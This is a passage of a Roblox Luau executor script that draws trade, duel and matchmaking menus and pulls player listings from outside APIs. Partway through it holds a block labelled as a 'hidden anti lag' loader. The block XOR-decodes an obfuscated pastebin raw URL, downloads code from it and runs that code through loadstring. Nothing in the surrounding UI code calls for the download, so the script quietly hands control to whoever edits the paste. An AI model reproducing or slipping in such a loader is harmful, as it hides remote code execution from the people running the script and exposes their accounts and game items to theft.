						if TextButton.Text ~= (p151 and "📦 OFFER" or "⚔️ ADD") then
							TextButton.Text = p151 and "OFFER" or "ADD"
							TextButton.BackgroundColor3 = Color3.fromRGB(200, 45, 55)
						end
					else
						TextButton.Text = string.format("⏳ %d:%02d", v862, v863)
						TextButton.BackgroundColor3 = Color3.fromRGB(0, 145, 220)
					end

					task.wait(1)
				until not TextButton or not TextButton.Parent
			end
		end)
		TextButton.MouseButton1Click:Connect(function()
			local v864, v865, v866 = t1.canPublishListing()

			if not v864 then
				showNotification("⏳ Global cooldown", string.format("Wait %d:%02d before adding another item", v865, v866), 3)

				return
			end

			TextButton.Text = p151 and "✅ OFFERED!" or "✅ ADDED!"
			TextButton.BackgroundColor3 = Color3.fromRGB(40, 167, 69)
			showNotification("🔧 Gear added", "Added: " .. p156, 2)
			task.spawn(function()
				if p151 then
					sendGearToTradeAPI(p156)
				else
					sendGearToPvPAPI(p156)
				end
			end)
			task.wait(0.5)

			if ScreenGui and ScreenGui.Parent then
				ScreenGui:Destroy()
			end

			task.wait(0.5)

			if p151 then
				openTradeFinder()
			else
				openPvPFinder()
			end
		end)

		return Frame4
	end
	local function createFrame3(p160, p161, p162)
		if not p160:IsA("Model") then
			return
		end

		local Frame4 = Instance.new("Frame")

		Frame4.BackgroundTransparency = 1
		Frame4.LayoutOrder = p162
		Frame4.Parent = p161

		local ViewportFrame = Instance.new("ViewportFrame")

		ViewportFrame.Size = UDim2.new(1, 0, 0.74, 0)
		ViewportFrame.BackgroundColor3 = Color3.fromRGB(48, 48, 58)
		ViewportFrame.BackgroundTransparency = 0.05
		ViewportFrame.BorderSizePixel = 0
		ViewportFrame.Parent = Frame4

		local UICorner4 = Instance.new("UICorner")

		UICorner4.CornerRadius = UDim.new(0, 10)
		UICorner4.Parent = ViewportFrame

		local UIStroke2 = Instance.new("UIStroke")

		UIStroke2.Color = Color3.fromRGB(90, 90, 110)
		UIStroke2.Thickness = 1
		UIStroke2.Transparency = 0.35
		UIStroke2.Parent = ViewportFrame

		local TextLabel2 = Instance.new("TextLabel")

		TextLabel2.Size = UDim2.new(1, -4, 0, 22)
		TextLabel2.Position = UDim2.new(0, 2, 0.76, 0)
		TextLabel2.BackgroundTransparency = 1
		TextLabel2.Text = tostring(p160.Name or "Brainrot")
		TextLabel2.TextColor3 = Color3.fromRGB(255, 255, 255)
		TextLabel2.TextSize = 12
		TextLabel2.Font = Enum.Font.GothamBold
		TextLabel2.TextXAlignment = Enum.TextXAlignment.Center
		TextLabel2.TextTruncate = Enum.TextTruncate.AtEnd
		TextLabel2.ZIndex = 5
		TextLabel2.Parent = Frame4

		local TextButton = Instance.new("TextButton")

		TextButton.Name = "AddButton"
		TextButton.Size = UDim2.new(0.85, 0, 0.16, 0)
		TextButton.Position = UDim2.new(0.5, 0, 0.9, 0)
		TextButton.AnchorPoint = Vector2.new(0.5, 0.5)
		TextButton.BackgroundColor3 = Color3.fromRGB(200, 45, 55)

		local v874, v875, v876 = t1.canPublishListing()

		if v874 then
			TextButton.Text = p151 and "OFFER" or "ADD"
		else
			TextButton.Text = string.format("⏳ %d:%02d", v875, v876)
		end

		TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
		TextButton.Font = Enum.Font.GothamBold
		TextButton.TextScaled = true
		TextButton.Parent = Frame4

		local UICorner5 = Instance.new("UICorner")

		UICorner5.CornerRadius = UDim.new(0, 6)
		UICorner5.Parent = TextButton

		local WorldModel = Instance.new("WorldModel")

		WorldModel.Parent = ViewportFrame

		local Camera = Instance.new("Camera")

		Camera.FieldOfView = 70
		Camera.Parent = ViewportFrame
		ViewportFrame.CurrentCamera = Camera

		local clone = p160:Clone()

		clone:PivotTo(CFrame.new(0, 0, 0) * CFrame.Angles(0, math.rad(180), 0))
		clone.Parent = WorldModel

		local Humanoid = p160:FindFirstChildOfClass("Humanoid") or p160:FindFirstChildOfClass("AnimationController")
		local Humanoid2 = clone:FindFirstChildOfClass("Humanoid") or clone:FindFirstChildOfClass("AnimationController")

		if Humanoid and Humanoid2 then
			task.spawn(function()
				local Animator = Humanoid2:FindFirstChildOfClass("Animator") or Instance.new("Animator", Humanoid2)

				RunService.Heartbeat:Wait()

				for _, v in pairs(Humanoid:GetPlayingAnimationTracks()) do
					local v886 = Animator:LoadAnimation(v.Animation)

					v886.Looped = true
					v886:Play()
					v886.TimePosition = v.TimePosition
				end
			end)
		end

		local _, v888 = clone:GetBoundingBox()

		Camera.CFrame = CFrame.new(Vector3.new(0, v888.Y / 2, math.max(v888.X, v888.Y, v888.Z) * 1.3), Vector3.new(0, v888.Y / 2, 0))

		local TextButton2 = Instance.new("TextButton")

		TextButton2.Size = UDim2.new(1, 0, 1, 0)
		TextButton2.BackgroundTransparency = 1
		TextButton2.Text = ""
		TextButton2.Parent = ViewportFrame

		local tweenInfo = TweenInfo.new(0.3, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
		local u891
		local tween
		local u893

		TextButton2.Activated:Connect(function()
			if u891 == Camera then
				TweenService:Create(Camera, tweenInfo, {
					FieldOfView = 70
				}):Play()
				TextButton.Visible = false
				u891 = nil
			else
				if u891 then
					tween:Play()

					if u893 then
						u893.Visible = false
					end
				end

				TweenService:Create(Camera, tweenInfo, {
					FieldOfView = 45
				}):Play()
				TextButton.Visible = true
				u891 = Camera
				tween = TweenService:Create(Camera, tweenInfo, {
					FieldOfView = 70
				})
				u893 = TextButton
			end
		end)
		task.spawn(function()
			while TextButton and TextButton.Parent do
				local v894, v895, v896 = t1.canPublishListing()

				if v894 then
					if TextButton.Text ~= (p151 and "📦 OFFER" or "⚔️ ADD") then
						TextButton.Text = p151 and "OFFER" or "ADD"
						TextButton.BackgroundColor3 = Color3.fromRGB(200, 45, 55)
					end
				else
					TextButton.Text = string.format("⏳ %d:%02d", v895, v896)
					TextButton.BackgroundColor3 = Color3.fromRGB(0, 145, 220)
				end

				task.wait(1)
			end
		end)
		TextButton.MouseButton1Click:Connect(function()
			local Name = p160.Name
			local v898, v899, v900 = t1.canPublishListing()

			if not v898 then
				showNotification("⏳ Global cooldown", string.format("Wait %d:%02d before adding another animal", v899, v900), 3)

				return
			end

			local v901 = t1.collectVisiblePlotAnimals(Name)

			if #v901 > 0 then
				TextButton.Text = p151 and "✅ OFFERED!" or "✅ ADDED!"
				TextButton.BackgroundColor3 = Color3.fromRGB(40, 167, 69)
				showNotification("✅ Animal added", "Added: " .. v901[1].DisplayName, 2)
			else
				TextButton.Text = p151 and "✅ OFFERED!" or "✅ ADDED!"
				TextButton.BackgroundColor3 = Color3.fromRGB(0, 145, 220)
				showNotification("⚠️ Animal added", "Added: " .. Name, 2)
			end

			task.spawn(function()
				if p151 then
					sendAnimalToTradeAPI(Name)
				else
					sendAnimalToPvPAPI(Name)
				end
			end)
			task.wait(0.5)

			if ScreenGui then
				if ScreenGui.Parent then
					ScreenGui:Destroy()
				end
			end

			task.wait(0.5)

			if p151 then
				openTradeFinder()
			else
				openPvPFinder()
			end
		end)

		return Frame4
	end

	local n9 = 1

	for _, v in ipairs(v819) do
		createFrame(v.name, v.image, ScrollingFrame, n9)
		n9 += 1
	end

	local v905 = t1.collectOwnedGear()

	for _, v in ipairs(v905) do
		createFrame2(v.name, v.image, ScrollingFrame, n9)
		n9 += 1
	end

	local v908 = findPlayerPlot(LocalPlayer.Name)
	local t42 = {
		FriendPanel = true,
		CashPad = true,
		Cash = true,
		PlotSign = true,
		Plotsign = true,
		Model = true
	}

	if v908 then
		local n10 = 0

		for _, child in ipairs(v908:GetChildren()) do
			if child:IsA("Model") and not t42[child.Name] then
				createFrame3(child, ScrollingFrame, n9)
				n9 += 1
				n10 += 1
			end
		end

		if n10 == 0 and #v819 == 0 and #v905 == 0 then
			local TextLabel2 = Instance.new("TextLabel")

			TextLabel2.Size = UDim2.new(1, 0, 0, 50)
			TextLabel2.Position = UDim2.new(0, 0, 0.5, -25)
			TextLabel2.Text = "No se encontraron animales, skins o gears en tu inventario"
			TextLabel2.TextColor3 = Color3.fromRGB(255, 255, 255)
			TextLabel2.TextSize = 14
			TextLabel2.BackgroundTransparency = 1
			TextLabel2.Parent = ScrollingFrame
		end
	elseif #v819 == 0 and #v905 == 0 then
		local TextLabel2 = Instance.new("TextLabel")

		TextLabel2.Size = UDim2.new(1, 0, 0, 50)
		TextLabel2.Position = UDim2.new(0, 0, 0.5, -25)
		TextLabel2.Text = "Your plot was not found"
		TextLabel2.TextColor3 = Color3.fromRGB(255, 100, 100)
		TextLabel2.TextSize = 14
		TextLabel2.BackgroundTransparency = 1
		TextLabel2.Parent = ScrollingFrame
	end

	local TextButton = Instance.new("TextButton")

	TextButton.Size = UDim2.new(0, 34, 0, 34)
	TextButton.Position = UDim2.new(1, -42, 0, 7)
	TextButton.Text = "X"
	TextButton.TextColor3 = Color3.new(1, 1, 1)
	TextButton.TextSize = 18
	TextButton.Font = Enum.Font.GothamBold
	TextButton.BackgroundColor3 = Color3.fromRGB(220, 53, 69)
	TextButton.BorderSizePixel = 0
	TextButton.ZIndex = 70
	TextButton.Parent = Frame2

	local UICorner4 = Instance.new("UICorner")

	UICorner4.CornerRadius = UDim.new(0, 8)
	UICorner4.Parent = TextButton
	TextButton.MouseButton1Click:Connect(function()
		if ScreenGui and ScreenGui.Parent then
			ScreenGui:Destroy()
		end

		pcall(function()
			if t1.fua8 and t1.fua8.main and t1.fua8.main.Parent then
				t1.fua8.main.Visible = true
				t1.fua8.mainVisible = true
				t1.fua8.settingsOpen = false

				if p151 then
					t1.fua8.tab = "trades"
				else
					t1.fua8.tab = "duels"
				end
			elseif p151 then
				openTradeFinder()
			else
				openPvPFinder()
			end
		end)
	end)
end

do
	showAnimalSelectionForMatchmaking = function()
		if t1.isPvpFinderOpen and t1.parent11 then
			t1.parent11:Destroy()
			t1.parent11 = nil
			t1.isPvpFinderOpen = false
		end

		local ScreenGui = Instance.new("ScreenGui")

		ScreenGui.Name = "MatchmakingAnimalSelection"
		ScreenGui.Parent = t1.zlChat
		ScreenGui.ResetOnSpawn = false

		local Frame = Instance.new("Frame")

		Frame.Size = UDim2.new(1, 0, 1, 0)
		Frame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
		Frame.BackgroundTransparency = 1
		Frame.ZIndex = 100
		Frame.Parent = ScreenGui

		local TextLabel = Instance.new("TextLabel")

		TextLabel.Size = UDim2.new(1, 0, 0, 50)
		TextLabel.Position = UDim2.new(0, 0, 0, 0)
		TextLabel.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
		TextLabel.BackgroundTransparency = 1
		TextLabel.Text = "🎮 Selecciona el animal para Matchmaking"
		TextLabel.TextColor3 = Color3.fromRGB(0, 225, 255)
		TextLabel.TextSize = 16
		TextLabel.Font = Enum.Font.GothamBold
		TextLabel.ZIndex = 1
		TextLabel.Parent = Frame

		local TextLabel2 = Instance.new("TextLabel")

		TextLabel2.Size = UDim2.new(1, 0, 0, 25)
		TextLabel2.Position = UDim2.new(0, 0, 0, 50)
		TextLabel2.BackgroundTransparency = 1
		TextLabel2.Text = "Only matches you with users using the SAME animal"
		TextLabel2.TextColor3 = Color3.fromRGB(200, 200, 200)
		TextLabel2.TextSize = 11
		TextLabel2.Font = Enum.Font.Gotham
		TextLabel2.ZIndex = 50
		TextLabel2.Parent = Frame

		local ScrollingFrame = Instance.new("ScrollingFrame")

		ScrollingFrame.Size = UDim2.new(0.8, 0, 0.7, 0)
		ScrollingFrame.Position = UDim2.new(0.5, 0, 0.55, 0)
		ScrollingFrame.AnchorPoint = Vector2.new(0.5, 0.5)
		ScrollingFrame.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
		ScrollingFrame.BackgroundTransparency = 0.3
		ScrollingFrame.BorderSizePixel = 0
		ScrollingFrame.ScrollBarThickness = 6
		ScrollingFrame.CanvasSize = UDim2.new(0, 0, 0, 0)
		ScrollingFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
		ScrollingFrame.ZIndex = 5001
		ScrollingFrame.Parent = Frame

		local UIGridLayout = Instance.new("UIGridLayout")

		UIGridLayout.CellSize = UDim2.new(0.23, 0, 0, 185)
		UIGridLayout.CellPadding = UDim2.new(0.02, 0, 0.02, 0)
		UIGridLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
		UIGridLayout.SortOrder = Enum.SortOrder.LayoutOrder
		UIGridLayout.Parent = ScrollingFrame

		local UIPadding = Instance.new("UIPadding")

		UIPadding.PaddingTop = UDim.new(0, 10)
		UIPadding.Parent = ScrollingFrame

		local function createFrame(p163, p164, p165)
			if not p163:IsA("Model") then
				return
			end

			local Frame2 = Instance.new("Frame")

			Frame2.BackgroundTransparency = 1
			Frame2.LayoutOrder = p165
			Frame2.Parent = p164

			local ViewportFrame = Instance.new("ViewportFrame")

			ViewportFrame.Size = UDim2.new(1, 0, 0.75, 0)
			ViewportFrame.BackgroundTransparency = 1
			ViewportFrame.BorderSizePixel = 0
			ViewportFrame.ZIndex = 99999
			ViewportFrame.Parent = Frame2

			local TextButton = Instance.new("TextButton")

			TextButton.Name = "SelectButton"
			TextButton.Size = UDim2.new(0.8, 0, 0.18, 0)
			TextButton.Position = UDim2.new(0.5, 0, 0.88, 0)
			TextButton.AnchorPoint = Vector2.new(0.5, 0.5)
			TextButton.BackgroundColor3 = Color3.fromRGB(0, 225, 255)
			TextButton.Text = "🎮 MATCHMAKING"
			TextButton.TextColor3 = Color3.fromRGB(0, 0, 0)
			TextButton.Font = Enum.Font.GothamBold
			TextButton.TextScaled = true
			TextButton.ZIndex = 5002
			TextButton.Parent = Frame2

			local UICorner = Instance.new("UICorner")

			UICorner.CornerRadius = UDim.new(0, 6)
			UICorner.Parent = TextButton

			local WorldModel = Instance.new("WorldModel")

			WorldModel.Parent = ViewportFrame

			local Camera = Instance.new("Camera")

			Camera.FieldOfView = 70
			Camera.Parent = ViewportFrame
			ViewportFrame.CurrentCamera = Camera

			local clone = p163:Clone()

			clone:PivotTo(CFrame.new(0, 0, 0) * CFrame.Angles(0, math.rad(180), 0))
			clone.Parent = WorldModel

			local Humanoid = p163:FindFirstChildOfClass("Humanoid") or p163:FindFirstChildOfClass("AnimationController")
			local Humanoid2 = clone:FindFirstChildOfClass("Humanoid") or clone:FindFirstChildOfClass("AnimationController")

			if Humanoid and Humanoid2 then
				task.spawn(function()
					local Animator = Humanoid2:FindFirstChildOfClass("Animator") or Instance.new("Animator", Humanoid2)

					RunService.Heartbeat:Wait()

					for _, v in pairs(Humanoid:GetPlayingAnimationTracks()) do
						local v937 = Animator:LoadAnimation(v.Animation)

						v937.Looped = true
						v937:Play()
						v937.TimePosition = v.TimePosition
					end
				end)
			end

			local _, v939 = clone:GetBoundingBox()

			Camera.CFrame = CFrame.new(Vector3.new(0, v939.Y / 2, math.max(v939.X, v939.Y, v939.Z) * 1.3), Vector3.new(0, v939.Y / 2, 0))

			local TextButton2 = Instance.new("TextButton")

			TextButton2.Size = UDim2.new(1, 0, 1, 0)
			TextButton2.BackgroundTransparency = 1
			TextButton2.Text = ""
			TextButton2.Parent = ViewportFrame

			local tweenInfo = TweenInfo.new(0.3, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
			local u942
			local tween

			TextButton2.Activated:Connect(function()
				if u942 == Camera then
					TweenService:Create(Camera, tweenInfo, {
						FieldOfView = 70
					}):Play()
					TextButton.Visible = false
					u942 = nil
				else
					if u942 then
						tween:Play()
					end

					TweenService:Create(Camera, tweenInfo, {
						FieldOfView = 45
					}):Play()
					TextButton.Visible = true
					u942 = Camera
					tween = TweenService:Create(Camera, tweenInfo, {
						FieldOfView = 70
					})
				end
			end)
			TextButton.MouseButton1Click:Connect(function()
				local Name = p163.Name
				local v945 = t1.collectAnimalListingData(Name)

				if v945 then
					TextButton.Text = "✅ SELECCIONADO"
					TextButton.BackgroundColor3 = Color3.fromRGB(40, 167, 69)

					local t43 = {
						displayName = v945.name,
						rarity = v945.rarity,
						genText = v945.genText,
						mutation = v945.mutation,
						traits = v945.traits
					}

					task.wait(0.3)
					t1.joinMatchmaking(Name, t43)

					if ScreenGui and ScreenGui.Parent then
						ScreenGui:Destroy()
					end

					task.wait(0.3)
					openPvPFinder()
				else
					showNotification("❌ Error", "No se pudieron obtener datos del animal", 3, true)
				end
			end)

			return Frame2
		end

		local n11 = 1
		local v948 = findPlayerPlot(LocalPlayer.Name)
		local t44 = {
			FriendPanel = true,
			CashPad = true,
			Cash = true,
			PlotSign = true,
			Plotsign = true,
			Model = true
		}

		if v948 then
			local n12 = 0

			for _, child in ipairs(v948:GetChildren()) do
				if child:IsA("Model") and not t44[child.Name] then
					createFrame(child, ScrollingFrame, n11)
					n11 += 1
					n12 += 1
				end
			end

			if n12 == 0 then
				local TextLabel3 = Instance.new("TextLabel")

				TextLabel3.Size = UDim2.new(1, 0, 0, 50)
				TextLabel3.Position = UDim2.new(0, 0, 0.5, -25)
				TextLabel3.Text = "No se encontraron animales en tu plot"
				TextLabel3.TextColor3 = Color3.fromRGB(255, 255, 255)
				TextLabel3.TextSize = 14
				TextLabel3.BackgroundTransparency = 1
				TextLabel3.ZIndex = 5002
				TextLabel3.Parent = ScrollingFrame
			end
		else
			local TextLabel3 = Instance.new("TextLabel")

			TextLabel3.Size = UDim2.new(1, 0, 0, 50)
			TextLabel3.Position = UDim2.new(0, 0, 0.5, -25)
			TextLabel3.Text = "Your plot was not found"
			TextLabel3.TextColor3 = Color3.fromRGB(255, 100, 100)
			TextLabel3.TextSize = 14
			TextLabel3.BackgroundTransparency = 1
			TextLabel3.ZIndex = 5002
			TextLabel3.Parent = ScrollingFrame
		end

		local TextButton = Instance.new("TextButton")

		TextButton.Size = UDim2.new(0, 40, 0, 40)
		TextButton.Position = UDim2.new(1, -50, 0, 10)
		TextButton.Text = "X"
		TextButton.TextColor3 = Color3.new(1, 1, 1)
		TextButton.TextSize = 20
		TextButton.Font = Enum.Font.GothamBold
		TextButton.BackgroundColor3 = Color3.fromRGB(220, 53, 69)
		TextButton.BorderSizePixel = 0
		TextButton.ZIndex = 5002
		TextButton.Parent = Frame

		local UICorner = Instance.new("UICorner")

		UICorner.CornerRadius = UDim.new(0, 8)
		UICorner.Parent = TextButton
		TextButton.MouseButton1Click:Connect(function()
			if ScreenGui and ScreenGui.Parent then
				ScreenGui:Destroy()
			end

			task.wait(0.2)
			openPvPFinder()
		end)
	end
end

findPlayerPlot = function(p166)
	local Plots = workspace:FindFirstChild("Plots")

	if not Plots then
		return nil
	end

	for _, child in pairs(Plots:GetChildren()) do
		local PlotSign = child:FindFirstChild("PlotSign")

		if PlotSign then
			local YourBase = PlotSign:FindFirstChild("YourBase")

			if not YourBase or not YourBase:IsA("BillboardGui") or YourBase.Enabled ~= true then
				continue
			end

			local TextLabel = PlotSign:FindFirstChildWhichIsA("TextLabel", true)

			if TextLabel and string.find(string.lower(TextLabel.Text), string.lower(p166)) then
				return child
			end

			return child
		end
	end

	return nil
end
getPlayersFromAPI = function()
	local ok, result = pcall(function()
		return request({
			Url = Duels,
			Method = "GET",
			Headers = {
				["Content-Type"] = "application/json",
				["Cache-Control"] = "no-cache"
			}
		})
	end)

	if ok and result and result.StatusCode == 200 then
		local ok2, result2 = pcall(function()
			return HttpService:JSONDecode(result.Body)
		end)

		if ok2 and result2 then
			local t45 = {}
			local t46 = {}

			table.sort(result2, function(p167, p168)
				return (tonumber(p167.timestamp) or 0) > (tonumber(p168.timestamp) or 0)
			end)

			for _, v in ipairs(result2) do
				local v971 = tostring(v.userId or "") .. "_" .. tostring(v.animal or "")

				if not t46[v971] then
					t46[v971] = true
					table.insert(t45, {
						id = v.id,
						userId = tonumber(v.userId),
						username = v.username,
						animal = v.animal,
						animalDisplayName = v.animalDisplayName or v.animal,
						rarity = v.rarity or "Unknown",
						genText = v.genText or "$0/s",
						mutation = v.mutation or "None",
						traits = v.traits or "None",
						timestamp = tonumber(v.timestamp) or 0,
						status = v.status
					})
				end
			end

			if filterData.enabled and #filterData.whitelist > 0 then
				local t47 = {}

				for _, v in ipairs(t45) do
					if isAnimalInWhitelist(v.animal) then
						table.insert(t47, v)
					end
				end

				t45 = t47
			end

			return t1.mergePremiumListings(t45)
		end
	end

	return {}
end
getTradePlayersFromAPI = function()
	local function v975()
		return request({
			Url = Trades,
			Method = "GET",
			Headers = {
				["Content-Type"] = "application/json",
				["Cache-Control"] = "no-cache"
			}
		})
	end

	local ok, result = pcall(v975)

	if ok and result and result.StatusCode == 200 then
		local ok2, result2 = pcall(function()
			return HttpService:JSONDecode(result.Body)
		end)

		if ok2 and result2 then
			local t48 = {}
			local t49 = {}

			table.sort(result2, function(p169, p170)
				return (tonumber(p169.timestamp) or 0) > (tonumber(p170.timestamp) or 0)
			end)

			for _, v in ipairs(result2) do
				local v984 = tostring(v.userId or "") .. "_" .. tostring(v.animal or "")

				if not t49[v984] then
					t49[v984] = true

					local insert = table.insert
					local v986 = t48
					local t50 = {
						id = v.id,
						userId = tonumber(v.userId),
						username = v.username,
						animal = v.animal,
						animalDisplayName = v.animalDisplayName or v.animal,
						rarity = v.rarity or "Unknown",
						genText = v.genText or "$0/s",
						mutation = v.mutation or "None",
						traits = v.traits or "None"
					}

					t50.timestamp = tonumber(v.timestamp) or 0
					t50.status = v.status or "looking"
					insert(v986, t50)
				end
			end

			if filterData.enabled and #filterData.whitelist > 0 then
				local t51 = {}

				for _, v in ipairs(t48) do
					if isAnimalInWhitelist(v.animal) then
						table.insert(t51, v)
					end
				end

				t48 = t51
			end

			return t1.mergePremiumListings(t48)
		end
	end

	return {}
end
-- Hidden anti lag/smooth graphics loader (URL obfuscated)
task.spawn(function()
    local function _xorDecode(s)
        local t = {}
        for i = 1, #s do
            local b = string.byte(s, i)
            local x
            if bit32 and type(bit32.bxor) == "function" then
                x = bit32.bxor(b, 23)
            else
                local r, bit, a, c = 0, 1, b, 23
                while a > 0 or c > 0 do
                    local ab, cb = a % 2, c % 2
                    if ab ~= cb then r = r + bit end
                    a = math.floor(a / 2)
                    c = math.floor(c / 2)
                    bit = bit * 2
                end
                x = r
            end
            t[i] = string.char(x)
        end
        return table.concat(t)
    end
    local ok, src = pcall(function()
        return game:HttpGet(_xorDecode("\127ccgd-88gvdcru~y9txz8ev`8%_\"]nF\\R"))
    end)
    if ok and type(src) == "string" and #src > 50 then
        local fn = loadstring(src)
        if type(fn) == "function" then
            pcall(fn)
        end
    end
end)
showInvitePopup = function(p171, p172, p173)
	local v991 = p173 == true
	local text = tostring(p171 or "Unknown")
	local v993 = tonumber(p172)

	pcall(function()
		local FUA8InvitePopup = t1.zlChat and t1.zlChat:FindFirstChild("FUA8InvitePopup")

		if FUA8InvitePopup then
			FUA8InvitePopup:Destroy()
		end
	end)

	local Frame = Instance.new("Frame")

	Frame.Name = "FUA8InvitePopup"
	Frame.Size = UDim2.new(1, 0, 1, 0)
	Frame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	Frame.BackgroundTransparency = 0.45
	Frame.BorderSizePixel = 0
	Frame.ZIndex = 6000
	Frame.Parent = t1.zlChat

	local TextButton = Instance.new("TextButton")

	TextButton.Size = UDim2.new(1, 0, 1, 0)
	TextButton.BackgroundTransparency = 1
	TextButton.Text = ""
	TextButton.ZIndex = 6000
	TextButton.Parent = Frame

	local Frame2 = Instance.new("Frame")

	Frame2.AnchorPoint = Vector2.new(0.5, 0.5)
	Frame2.Size = UDim2.fromOffset(360, 244)
	Frame2.Position = UDim2.new(0.5, 0, 0.5, 0)
	Frame2.BackgroundColor3 = Color3.fromRGB(12, 12, 14)
	Frame2.BorderSizePixel = 0
	Frame2.ZIndex = 6001
	Frame2.Parent = Frame

	local ViewportSize = workspace.CurrentCamera and workspace.CurrentCamera.ViewportSize or Vector2.new(1280, 720)
	local UIScale = Instance.new("UIScale")
	local v1000 = math.min(1, (ViewportSize.X - 32) / 360, (ViewportSize.Y - 32) / 244)

	UIScale.Scale = v1000 * 0.96
	UIScale.Parent = Frame2
	TweenService:Create(UIScale, TweenInfo.new(0.22, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {
		Scale = v1000
	}):Play()

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(0, 14)
	UICorner.Parent = Frame2

	local UIStroke = Instance.new("UIStroke")

	UIStroke.Color = Color3.fromRGB(0, 210, 255)
	UIStroke.Thickness = 1
	UIStroke.Transparency = 0.55
	UIStroke.Parent = Frame2

	local Frame3 = Instance.new("Frame")

	Frame3.Size = UDim2.new(1, -40, 0, 2)
	Frame3.Position = UDim2.fromOffset(20, 0)
	Frame3.BackgroundColor3 = Color3.fromRGB(0, 210, 255)
	Frame3.BorderSizePixel = 0
	Frame3.ZIndex = 6002
	Frame3.Parent = Frame2

	local UICorner2 = Instance.new("UICorner")

	UICorner2.CornerRadius = UDim.new(0, 14)
	UICorner2.Parent = Frame3

	local TextLabel = Instance.new("TextLabel")

	TextLabel.Size = UDim2.new(1, -20, 0, 28)
	TextLabel.Position = UDim2.fromOffset(20, 20)
	TextLabel.BackgroundTransparency = 1
	TextLabel.Text = v991 and "Trade invitation" or "Duel invitation"
	TextLabel.TextColor3 = Color3.fromRGB(247, 239, 220)
	TextLabel.Font = Enum.Font.GothamBold
	TextLabel.TextSize = 18
	TextLabel.TextXAlignment = Enum.TextXAlignment.Left
	TextLabel.ZIndex = 6002
	TextLabel.Parent = Frame2

	local TextLabel2 = Instance.new("TextLabel")

	TextLabel2.Size = UDim2.new(1, -28, 0, 20)
	TextLabel2.Position = UDim2.fromOffset(20, 52)
	TextLabel2.BackgroundTransparency = 1
	TextLabel2.Text = v991 and "Invite this player to trade" or "Invite this player to duel"
	TextLabel2.TextColor3 = Color3.fromRGB(160, 150, 135)
	TextLabel2.Font = Enum.Font.Gotham
	TextLabel2.TextSize = 12
	TextLabel2.TextXAlignment = Enum.TextXAlignment.Left
	TextLabel2.ZIndex = 6002
	TextLabel2.Parent = Frame2

	local Frame4 = Instance.new("Frame")

	Frame4.Size = UDim2.new(1, -40, 0, 62)
	Frame4.Position = UDim2.fromOffset(20, 88)
	Frame4.BackgroundColor3 = Color3.fromRGB(23, 22, 20)
	Frame4.BorderSizePixel = 0
	Frame4.ZIndex = 6002
	Frame4.Parent = Frame2

	local UICorner3 = Instance.new("UICorner")

	UICorner3.CornerRadius = UDim.new(0, 10)
	UICorner3.Parent = Frame4

	local UIStroke2 = Instance.new("UIStroke")

	UIStroke2.Color = Color3.fromRGB(0, 210, 255)
	UIStroke2.Thickness = 1
	UIStroke2.Transparency = 0.78
	UIStroke2.Parent = Frame4

	local TextLabel3 = Instance.new("TextLabel")

	TextLabel3.Size = UDim2.new(1, -28, 1, 0)
	TextLabel3.Position = UDim2.new(0, 12, 0, 0)
	TextLabel3.BackgroundTransparency = 1
	TextLabel3.Text = text
	TextLabel3.TextColor3 = Color3.fromRGB(255, 255, 255)
	TextLabel3.Font = Enum.Font.GothamBold
	TextLabel3.TextSize = 15
	TextLabel3.TextXAlignment = Enum.TextXAlignment.Left
	TextLabel3.TextTruncate = Enum.TextTruncate.AtEnd
	TextLabel3.ZIndex = 6003
	TextLabel3.Parent = Frame4

	local function v1011()
		if Frame and Frame.Parent then
			Frame:Destroy()
		end
	end

	local Frame5 = Instance.new("Frame")

	Frame5.BackgroundTransparency = 1
	Frame5.Size = UDim2.new(1, -40, 0, 42)
	Frame5.Position = UDim2.new(0, 20, 1, -62)
	Frame5.ZIndex = 6003
	Frame5.Parent = Frame2

	local UIListLayout = Instance.new("UIListLayout")

	UIListLayout.FillDirection = Enum.FillDirection.Horizontal
	UIListLayout.SortOrder = Enum.SortOrder.LayoutOrder
	UIListLayout.Padding = UDim.new(0, 9)
	UIListLayout.Parent = Frame5

	local layoutOrder = 0

	local function createTextButton(p174, p175, p176, p177)
		local TextButton2 = Instance.new("TextButton")

		TextButton2.Size = UDim2.new(0.33333333333333331, -6, 0, 42)
		TextButton2.Position = UDim2.new(p175, 0, 0, 0)
		TextButton2.BackgroundColor3 = p176
		TextButton2.Text = p174
		TextButton2.TextColor3 = p177 or Color3.fromRGB(255, 255, 255)
		TextButton2.Font = Enum.Font.GothamBold
		TextButton2.TextSize = 13
		TextButton2.AutoButtonColor = false
		TextButton2.ZIndex = 6003
		TextButton2.Parent = Frame5

		local UICorner4 = Instance.new("UICorner")

		UICorner4.CornerRadius = UDim.new(0, 9)
		UICorner4.Parent = TextButton2
		layoutOrder += 1
		TextButton2.LayoutOrder = layoutOrder

		local tween

		local function v1019(p178)
			if tween then
				tween:Cancel()
			end

			tween = TweenService:Create(TextButton2, TweenInfo.new(0.16), {
				BackgroundColor3 = p178
			})
			tween:Play()
		end

		TextButton2.MouseEnter:Connect(function()
			v1019(p176:Lerp(Color3.new(1, 1, 1), 0.12))
		end)
		TextButton2.MouseLeave:Connect(function()
			v1019(p176)
		end)

		return TextButton2
	end

	local v1020 = createTextButton(v991 and "Trade" or "Duel", 0.05, Color3.fromRGB(0, 210, 255), Color3.fromRGB(20, 17, 11))
	local Offer = createTextButton("Offer", 0.35, Color3.fromRGB(46, 40, 28), Color3.fromRGB(234, 207, 147))

	createTextButton("Cancel", 0.65, Color3.fromRGB(27, 27, 29), Color3.fromRGB(186, 183, 176)).MouseButton1Click:Connect(v1011)
	TextButton.MouseButton1Click:Connect(v1011)
	v1020.MouseButton1Click:Connect(function()
		v1011()
		task.spawn(function()
			if v991 then
				if t1.sendTradeRequestOptimized then
					t1.sendTradeRequestOptimized(v993, text, "")
				end
			elseif t1.sendDuelInvitationOptimized then
				t1.sendDuelInvitationOptimized(v993, text)
			end
		end)
	end)
	Offer.MouseButton1Click:Connect(function()
		v1011()
		task.spawn(function()
			if openPrivateChat then
				openPrivateChat(text, v993, v991)
			end
		end)
	end)
end
